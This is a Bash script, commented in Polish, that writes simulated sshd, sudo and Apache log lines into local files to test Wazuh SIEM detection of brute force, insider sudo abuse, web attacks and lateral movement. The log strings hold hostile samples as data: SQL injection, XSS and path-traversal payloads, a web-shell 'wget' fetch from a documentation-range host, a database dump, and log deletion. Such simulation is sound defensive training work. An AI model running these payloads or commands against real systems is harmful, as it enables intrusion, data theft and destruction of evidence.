#!/usr/bin/env bash
# SYMULACJA incydentów: dopisuje do logów agentów Wazuha wiersze takie, jakie zapisałyby sshd, sudo, serwer WWW itd. przy ataku.
# Nie generuje żadnego ruchu sieciowego i niczego nie atakuje: to tylko tekst w plikach w katalogu logi/. Adresy "napastników" to adresy
# dokumentacyjne (203.0.113.0/24, 198.51.100.0/24), a wewnętrzny 192.0.2.10 to "przejęty" serwer WWW.
# Uruchom bez sudo:   ./symulacja.sh <scenariusz>      Scenariusze:
#   ssh          web01: zgadywanie haseł SSH, udane logowanie, sudo, nowe konto svc_backup (trwałość)
#   web          web01: skanowanie serwera WWW, SQL injection, XSS, przechodzenie katalogów, wgranie i użycie web shella
#   sudo         db01: nadużycie sudo przez pracownika (3 błędne hasła, odczyt /etc/shadow, zmiana hasła root)
#   ruch-boczny  db01: logowanie kluczem z przejętego web01 kontem svc_backup, zrzut bazy, ślady po sobie
#   wszystko     wszystkie po kolei z przerwą (domyślnie 120 s, zmiana: PRZERWA=60 ./symulacja.sh wszystko)
# Po scenariuszu odczekaj ok. minutę i otwórz w aplikacji „Nowy audyt” → „Z SIEM” (zakres czasu i host ułatwiają rozdzielenie incydentów).
set -euo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")"
WEB=ofiara-web01; DB=ofiara-db01
r() { echo $((RANDOM % 900 + 1000)); }
p() { echo $((40000 + RANDOM % 20000)); }
sys() { # sys <plik> <host> <treść>: wiersz w formacie syslog z bieżącym czasem
  [ -f "$1" ] || { echo "Brak $1 (uruchom najpierw kontenery)"; exit 1; }
  printf '%s %s %s\n' "$(LC_ALL=C date '+%b %e %H:%M:%S')" "$2" "$3" >> "$1"; }
www() { # www <ip> <metoda> <ścieżka> <kod> <rozmiar> <user-agent>: wiersz w formacie apache access_log
  printf '%s - - [%s] "%s %s HTTP/1.1" %s %s "-" "%s"\n' "$1" "$(LC_ALL=C date -u '+%d/%b/%Y:%H:%M:%S +0000')" "$2" "$3" "$4" "$5" "$6" >> logi/access_log; }

sc_ssh() {
  echo "[ssh] próby zgadywania haseł..."
  for u in admin test oracle ubuntu postgres guest ftp git; do
    sys logi/secure $WEB "sshd[$(r)]: Invalid user $u from 203.0.113.50 port $(p)"
    sys logi/secure $WEB "sshd[$(r)]: Failed password for invalid user $u from 203.0.113.50 port $(p) ssh2"; sleep 0.4
  done
  for i in 1 2 3 4 5 6 7 8 9 10; do sys logi/secure $WEB "sshd[$(r)]: Failed password for root from 203.0.113.50 port $(p) ssh2"; sleep 0.4; done
  echo "[ssh] udane logowanie, sudo, nowe konto..."; sleep 2
  sys logi/secure $WEB "sshd[2950]: Accepted password for deploy from 203.0.113.50 port 52011 ssh2"
  sys logi/secure $WEB "sshd[2950]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)"; sleep 2
  sys logi/secure $WEB "sudo[3012]:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"
  sys logi/secure $WEB "sudo[3012]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)"; sleep 2
  sys logi/secure $WEB "useradd[3099]: new group: name=svc_backup, GID=1002"
  sys logi/secure $WEB "useradd[3099]: new user: name=svc_backup, UID=1002, GID=1002, home=/home/svc_backup, shell=/bin/bash, from=/dev/pts/0"
  sys logi/secure $WEB "usermod[3105]: add 'svc_backup' to group 'wheel'"
}

sc_web() {
  local IP=198.51.100.77 UA_SKAN="Mozilla/5.00 (Nikto/2.1.6)" UA_SQL="sqlmap/1.7.2#stable (https://sqlmap.org)" UA="Mozilla/5.0 (X11; Linux x86_64)"
  echo "[web] skanowanie serwera (wiele błędów 400/403/404)..."
  for s in /admin /phpmyadmin /wp-login.php /.env /backup.zip /config.php /server-status /.git/config /cgi-bin/test.cgi /manager/html; do
    www $IP GET $s 404 196 "$UA_SKAN"; sleep 0.2
  done
  for i in $(seq 1 18); do www $IP GET "/%$i" 400 226 "$UA_SKAN"; sleep 0.15; done
  echo "[web] SQL injection (sqlmap)..."; sleep 1
  www $IP GET "/products.php?id=1%27%20OR%20%271%27=%271" 200 5123 "$UA_SQL"
  www $IP GET "/products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users--" 200 8841 "$UA_SQL"
  www $IP GET "/products.php?id=1;SELECT%20SLEEP(5)--" 200 5123 "$UA_SQL"
  www $IP GET "/search.php?q=%27%20UNION%20SELECT%201,2,table_name%20FROM%20information_schema.tables--" 200 7410 "$UA_SQL"
  echo "[web] XSS i przechodzenie katalogów..."; sleep 1
  www $IP GET "/search.php?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E" 200 3320 "$UA"
  www $IP GET "/index.php?page=../../../../etc/passwd" 200 1894 "$UA"
  www $IP GET "/download.php?file=../../../../etc/shadow" 403 289 "$UA"
  echo "[web] wgranie i użycie web shella..."; sleep 1
  www $IP POST "/upload.php" 200 412 "$UA"
  www $IP GET "/uploads/cmd.php?c=id" 200 54 "$UA"
  www $IP GET "/uploads/cmd.php?c=cat%20/etc/passwd" 200 1894 "$UA"
  www $IP GET "/uploads/cmd.php?c=wget%20http://203.0.113.9/payload.sh" 200 87 "$UA"
}

sc_sudo() {
  echo "[sudo] pracownik na db01 próbuje uzyskać uprawnienia roota..."
  sys logi/secure-db01 $DB "sshd[1180]: Accepted publickey for jan.kowalski from 192.0.2.44 port 50122 ssh2: RSA SHA256:Zk3rExampleFingerprintOnly"
  sys logi/secure-db01 $DB "sshd[1180]: pam_unix(sshd:session): session opened for user jan.kowalski(uid=1003) by (uid=0)"; sleep 2
  for i in 1 2 3; do sys logi/secure-db01 $DB "sudo[1250]: pam_unix(sudo:auth): authentication failure; logname=jan.kowalski uid=1003 euid=0 tty=/dev/pts/1 ruser=jan.kowalski rhost=  user=jan.kowalski"; sleep 0.5; done
  sys logi/secure-db01 $DB "sudo[1250]: jan.kowalski : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/home/jan.kowalski ; USER=root ; COMMAND=/bin/bash"; sleep 2
  sys logi/secure-db01 $DB "sudo[1262]: jan.kowalski : TTY=pts/1 ; PWD=/home/jan.kowalski ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"
  sys logi/secure-db01 $DB "sudo[1262]: pam_unix(sudo:session): session opened for user root(uid=0) by jan.kowalski(uid=1003)"; sleep 2
  sys logi/secure-db01 $DB "passwd[1271]: pam_unix(passwd:chauthtok): password changed for root"
}

sc_boczny() {
  echo "[ruch-boczny] logowanie na db01 z przejętego web01 kontem svc_backup..."
  sys logi/secure-db01 $DB "sshd[2210]: Accepted publickey for svc_backup from 192.0.2.10 port 43188 ssh2: RSA SHA256:Ab12ExampleFingerprintOnly"
  sys logi/secure-db01 $DB "sshd[2210]: pam_unix(sshd:session): session opened for user svc_backup(uid=1002) by (uid=0)"; sleep 2
  sys logi/secure-db01 $DB "sudo[2255]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/mysqldump --all-databases --single-transaction"
  sys logi/secure-db01 $DB "sudo[2255]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"; sleep 2
  sys logi/secure-db01 $DB "sudo[2260]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.cache.tgz /var/lib/mysql-dump"
  sys logi/secure-db01 $DB "sudo[2260]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"; sleep 2
  echo "[ruch-boczny] zacieranie śladów..."
  sys logi/secure-db01 $DB "sudo[2271]: svc_backup : TTY=pts/0 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/rm -f /var/log/secure /var/log/wtmp"
  sys logi/secure-db01 $DB "sudo[2271]: pam_unix(sudo:session): session opened for user root(uid=0) by svc_backup(uid=1002)"
  sys logi/secure-db01 $DB "sshd[2210]: pam_unix(sshd:session): session closed for user svc_backup"
}

case "${1:-}" in
  ssh) sc_ssh ;;
  web) sc_web ;;
  sudo) sc_sudo ;;
  ruch-boczny) sc_boczny ;;
  wszystko)
    for s in sc_ssh sc_web sc_sudo sc_boczny; do
      "$s"; [ "$s" = sc_boczny ] || { echo "(przerwa ${PRZERWA:-120} s, żeby incydenty rozdzielić w czasie)"; sleep "${PRZERWA:-120}"; }
    done ;;
  *) sed -n '2,11p' "$0" | sed 's/^# \{0,1\}//'; exit 1 ;;
esac
echo "Gotowe. Wazuh przetworzy wiersze w ciągu kilkudziesięciu sekund."
